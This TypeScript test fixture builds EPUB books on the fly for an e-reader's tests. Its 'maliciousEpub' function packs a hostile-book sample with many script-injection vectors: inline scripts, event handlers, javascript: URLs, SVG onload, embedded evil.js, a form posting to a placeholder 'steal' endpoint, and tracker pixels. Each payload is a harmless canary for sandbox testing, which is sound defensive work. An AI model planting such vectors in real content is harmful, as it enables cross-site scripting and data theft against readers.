// Small EPUBs made on the fly, so the tests carry no binary books.
import JSZip from 'jszip';
import { deflateSync, crc32 } from 'node:zlib';

/** A solid-colour PNG */
export function png(w: number, h: number, rgb: [number, number, number]): Buffer {
  const row = Buffer.concat([Buffer.from([0]), Buffer.from(Array.from({ length: w }, () => rgb).flat())]);
  const chunk = (type: string, data: Buffer) => {
    const body = Buffer.concat([Buffer.from(type, 'latin1'), data]);
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(body) >>> 0);
    return Buffer.concat([len, body, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0);
  ihdr.writeUInt32BE(h, 4);
  ihdr.set([8, 2, 0, 0, 0], 8);
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', ihdr),
    chunk('IDAT', deflateSync(Buffer.concat(Array.from({ length: h }, () => row)))),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

export interface EpubSpec {
  id: string;
  title: string;
  author: string;
  lang?: string;
  /** Body HTML of each chapter */
  chapters: { title: string; body: string }[];
  /** Extra files under OPS/ (images...) */
  files?: Record<string, Buffer | string>;
  /** Extra <head> content for every chapter */
  head?: string;
}

const MEDIA: Record<string, string> = { png: 'image/png', jpg: 'image/jpeg', svg: 'image/svg+xml', css: 'text/css', js: 'application/javascript' };

export async function makeEpub(spec: EpubSpec): Promise<Buffer> {
  const z = new JSZip();
  z.file('mimetype', 'application/epub+zip', { compression: 'STORE' });
  z.file(
    'META-INF/container.xml',
    '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OPS/package.opf" media-type="application/oebps-package+xml"/></rootfiles></container>',
  );
  const extra = Object.keys(spec.files ?? {});
  const items =
    spec.chapters.map((_, i) => `<item id="c${i}" href="c${i}.xhtml" media-type="application/xhtml+xml"/>`).join('') +
    extra.map((f, i) => `<item id="f${i}" href="${f}" media-type="${MEDIA[f.split('.').pop()!] ?? 'application/octet-stream'}"/>`).join('');
  const spine = spec.chapters.map((_, i) => `<itemref idref="c${i}"/>`).join('');
  z.file(
    'OPS/package.opf',
    `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">${spec.id}</dc:identifier><dc:title>${spec.title}</dc:title><dc:creator>${spec.author}</dc:creator><dc:language>${spec.lang ?? 'en'}</dc:language></metadata><manifest>${items}<item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/></manifest><spine>${spine}</spine></package>`,
  );
  z.file(
    'OPS/nav.xhtml',
    `<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><body><nav epub:type="toc"><ol>${spec.chapters
      .map((c, i) => `<li><a href="c${i}.xhtml">${c.title}</a></li>`)
      .join('')}</ol></nav></body></html>`,
  );
  for (const [name, data] of Object.entries(spec.files ?? {})) z.file(`OPS/${name}`, data);
  spec.chapters.forEach((c, i) =>
    z.file(
      `OPS/c${i}.xhtml`,
      `<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>${c.title}</title>${spec.head ?? ''}</head><body><h1>${c.title}</h1>${c.body}</body></html>`,
    ),
  );
  return z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
}

const PARA =
  'The harbour lay quiet under a low grey sky, and the boats knocked softly against the pier. ' +
  'She walked along the water and counted the gulls, the ropes, the lamps that had not yet been lit. ';
export const paragraphs = (n: number, tag: string) =>
  Array.from({ length: n }, (_, i) => `<p>${tag} paragraph ${i + 1}. ${PARA.repeat(2)}</p>`).join('');

/** A plain book with a few chapters of text */
export const plainEpub = (title = 'Harbour Days', author = 'Ann Author', id = 'plain-' + title, perChapter = 12) =>
  makeEpub({
    id,
    title,
    author,
    chapters: [
      { title: 'Chapter One', body: paragraphs(perChapter, 'First') },
      { title: 'Chapter Two', body: paragraphs(perChapter, 'Second') },
      { title: 'Chapter Three', body: paragraphs(perChapter, 'Third') },
    ],
  });

/** Text, then four full pages of pictures in a row, then more text: Read Aloud must turn through them. */
export function picturesEpub() {
  const colors: [number, number, number][] = [
    [200, 60, 60], [60, 160, 60], [60, 60, 200], [200, 160, 40], [120, 60, 160], [40, 160, 160], [90, 90, 90],
  ];
  const pic = (k: number) => `<div class="plate"><img src="p${k}.png" alt=""/></div>`;
  return makeEpub({
    id: 'pics-test',
    title: 'Harbour Pictures',
    author: 'Teste',
    head: '<style>.plate{break-before:column;break-after:column;page-break-before:always;page-break-after:always;} .plate img{width:100%;height:auto;}</style>',
    files: Object.fromEntries(colors.map((c, k) => [`p${k}.png`, png(200, 600, c)])),
    chapters: [
      { title: 'One', body: paragraphs(10, 'Before') + [0, 1, 2, 3].map(pic).join('') + paragraphs(10, 'After') + pic(4) + pic(5) + paragraphs(8, 'Closing') },
      { title: 'Two', body: pic(6) + paragraphs(12, 'Second') },
    ],
  });
}

/** Everything a hostile book might try. None of it may run. */
export function maliciousEpub() {
  const body = `
    <p id="intro">A perfectly ordinary opening paragraph about the sea.</p>
    <script>window.__pwned = (window.__pwned||[]).concat('inline script');</script>
    <img src="missing.png" onerror="window.parent.__pwned=(window.parent.__pwned||[]).concat('onerror');window.__pwned=(window.__pwned||[]).concat('onerror')"/>
    <svg xmlns="http://www.w3.org/2000/svg" onload="window.top.__pwned=(window.top.__pwned||[]).concat('svg onload')"><script>window.top.__pwned=(window.top.__pwned||[]).concat('svg script')</script></svg>
    <p><a id="jslink" href="javascript:window.top.__pwned=(window.top.__pwned||[]).concat('javascript link')">A link</a></p>
    <iframe src="javascript:window.top.__pwned=(window.top.__pwned||[]).concat('iframe')"></iframe>
    <object data="evil.js"></object><embed src="evil.js"/>
    <form action="https://example.invalid/steal"><input name="x" value="y"/><button id="formbtn">Send</button></form>
    <p onclick="window.top.__pwned=(window.top.__pwned||[]).concat('onclick')" id="clickme">Tap this paragraph.</p>
    <div style="background:url(javascript:window.top.__pwned=1)">styled</div>
    <meta http-equiv="refresh" content="0;url=javascript:window.top.__pwned=1"/>
    <img src="https://tracker.example.invalid/pixel.png" alt=""/>
    <link rel="stylesheet" href="https://tracker.example.invalid/style.css"/>
    ${paragraphs(4, 'Calm')}`;
  return makeEpub({
    id: 'evil-test',
    title: 'Innocent Looking Book',
    author: 'Mallory',
    head: '<script src="evil.js"></script><script>window.top.__pwned=(window.top.__pwned||[]).concat("head script")</script>',
    files: { 'evil.js': "window.top.__pwned=(window.top.__pwned||[]).concat('external script')" },
    chapters: [{ title: 'Trouble', body }],
  });
}
